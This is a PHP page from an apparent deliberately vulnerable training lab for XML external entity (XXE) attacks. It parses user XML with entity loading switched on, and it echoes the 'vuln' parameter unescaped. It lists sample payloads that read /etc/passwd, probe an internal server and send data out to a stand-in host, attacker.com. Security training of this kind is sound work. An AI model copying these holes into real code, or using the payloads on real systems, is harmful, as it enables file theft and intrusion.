<?php
// DVPS - XXE Lab
$vuln = $_GET['vuln'] ?? 'basic';
$xml_data = $_POST['xml'] ?? '';

if ($xml_data) {
    libxml_disable_entity_loader(false);

    switch($vuln) {
        case 'basic':
            // Basic XXE - no protection
            $dom = new DOMDocument();
            $dom->loadXML($xml_data, LIBXML_NOENT | LIBXML_DTDLOAD);
            $output = $dom->textContent;
            break;

        case 'oob':
            // Out-of-band XXE
            $dom = new DOMDocument();
            $dom->loadXML($xml_data, LIBXML_NOENT | LIBXML_DTDLOAD);
            $output = "OOB XXE attempted - check your server logs";
            break;

        case 'filtered':
            // With basic filter
            if (stripos($xml_data, 'ENTITY') !== false) {
                $output = "ENTITY declarations not allowed!";
            } else {
                $dom = new DOMDocument();
                $dom->loadXML($xml_data);
                $output = $dom->textContent;
            }
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>XXE Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>📄 XXE Lab</h1>
        <a href="../index.php">← Back to Injection Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> XXE</h3>
            <p>Try these payloads:</p>
            <ul>
                <li><strong>File Read:</strong> &lt;?xml version="1.0"?&gt;&lt;!DOCTYPE root [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;root&gt;&amp;xxe;&lt;/root&gt;</li>
                <li><strong>SSRF:</strong> &lt;!ENTITY xxe SYSTEM "http://internal.server:8080/"&gt;</li>
                <li><strong>OOB:</strong> &lt;!ENTITY % extract SYSTEM "http://attacker.com/collect"&gt;</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=basic">Basic XXE</a> |
            <a href="?vuln=oob">OOB XXE</a> |
            <a href="?vuln=filtered">With Filter</a>
        </div>

        <form method="POST">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            <textarea name="xml" style="width: 100%; height: 200px;"><?= htmlspecialchars($xml_data) ?></textarea><br>
            <button type="submit">Process XML</button>
        </form>

        <?php if (isset($output)): ?>
            <div class="result">
                <strong>Output:</strong><br>
                <pre><?= htmlspecialchars($output) ?></pre>
            </div>
        <?php endif; ?>
    </div>
</body>
</html>
